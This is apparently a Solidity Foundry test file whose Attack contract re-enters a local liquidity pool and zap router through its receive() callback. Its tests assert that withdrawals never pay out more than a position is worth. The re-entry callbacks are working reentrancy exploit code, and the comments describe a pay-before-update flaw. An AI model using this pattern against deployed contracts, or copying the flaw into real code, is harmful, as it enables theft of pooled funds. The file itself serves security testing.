// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import {Token, IToken} from "../src/Token.sol";
import {Pool} from "../src/Pool.sol";
import {ZapRouter} from "../src/ZapRouter.sol";

/// @notice The safe twin keeps split lock keys and completes CEI only for the LP
///         balance: `_remove` still pays the ETH leg before it updates
///         reserveEth/reserveToken, and only syncs at the end. A re-entrant
///         `exit()` therefore prices the remaining shares against pre-payout
///         reserves.
contract Attack is Test {
    Token token;
    Pool pool;
    ZapRouter router;

    address provider = address(0xBEEF);

    uint256 constant POOL_ETH = 1_000e18;
    uint256 constant POOL_TOKEN = 1_000e18;

    uint256 private armed;
    bool private zapArmed;

    receive() external payable {
        if (armed > 0) {
            armed -= 1;
            try pool.exit() {} catch {}
        }
        if (zapArmed) {
            zapArmed = false;
            try router.zapOut(1) {} catch {}
        }
    }

    function setUp() public {
        token = new Token("Curve DAO Token", "CRV", 18);
        pool = new Pool(IToken(address(token)));
        router = new ZapRouter(IToken(address(token)), pool);

        vm.deal(provider, POOL_ETH);
        token.mint(provider, POOL_TOKEN);
        vm.startPrank(provider);
        token.approve(address(pool), type(uint256).max);
        pool.addLiquidity{value: POOL_ETH}(POOL_TOKEN);
        vm.stopPrank();

        vm.deal(address(this), 500e18);
        token.mint(address(this), 500e18);
        token.approve(address(pool), type(uint256).max);
        pool.approve(address(router), type(uint256).max);
        token.approve(address(router), type(uint256).max);
    }

    /// Redeem half the position; the ETH leg re-enters `exit()`, which pays the
    /// remaining shares out of reserves that have not been debited yet.
    function test_G1_ReentrantExitOverpays() public {
        uint256 startValue = address(this).balance + token.balanceOf(address(this));

        uint256 lp = pool.addLiquidity{value: 200e18}(200e18);
        armed = 1;
        pool.removeLiquidity(lp / 2);
        pool.exit(); // unwind whatever is left

        uint256 endValue = address(this).balance + token.balanceOf(address(this));
        emit log_named_uint("start value", startValue);
        emit log_named_uint("end value", endValue);
        emit log_named_uint("lp left", pool.balanceOf(address(this)));
        emit log_named_uint("pool eth", address(pool).balance);

        assertLe(endValue, startValue, "unwind paid out more than the position was worth");
    }

    /// Two nested re-entries, to make sure one guard entry is not enough.
    function test_G2_NestedReentry() public {
        uint256 startValue = address(this).balance + token.balanceOf(address(this));

        uint256 lp = pool.addLiquidity{value: 200e18}(200e18);
        armed = 2;
        pool.removeLiquidity(lp / 3);
        if (pool.balanceOf(address(this)) > 0) pool.exit();

        uint256 endValue = address(this).balance + token.balanceOf(address(this));
        emit log_named_uint("start value", startValue);
        emit log_named_uint("end value", endValue);
        assertLe(endValue, startValue, "nested unwind paid out more than the position was worth");
    }

    /// Partial-zap path: `zapOut` pays the caller before its own accounting is
    /// settled, so a callback can strike again through the router.
    function test_G3_ZapRouterReentry() public {
        uint256 startValue = address(this).balance + token.balanceOf(address(this));

        uint256 lp = router.zapIn{value: 200e18}(200e18);
        zapArmed = true;
        armed = 1;
        router.zapOut(lp / 2);

        uint256 endValue = address(this).balance + token.balanceOf(address(this));
        emit log_named_uint("start value", startValue);
        emit log_named_uint("end value", endValue);
        assertLe(endValue, startValue, "router unwind paid out more than the position was worth");
    }

    /// Plain single unwind must stay exact.
    function test_G4_SingleUnwindIsExact() public {
        uint256 startValue = address(this).balance + token.balanceOf(address(this));
        uint256 lp = pool.addLiquidity{value: 200e18}(200e18);
        pool.removeLiquidity(lp);
        uint256 endValue = address(this).balance + token.balanceOf(address(this));
        assertEq(endValue, startValue, "single unwind must be exact");
    }
}
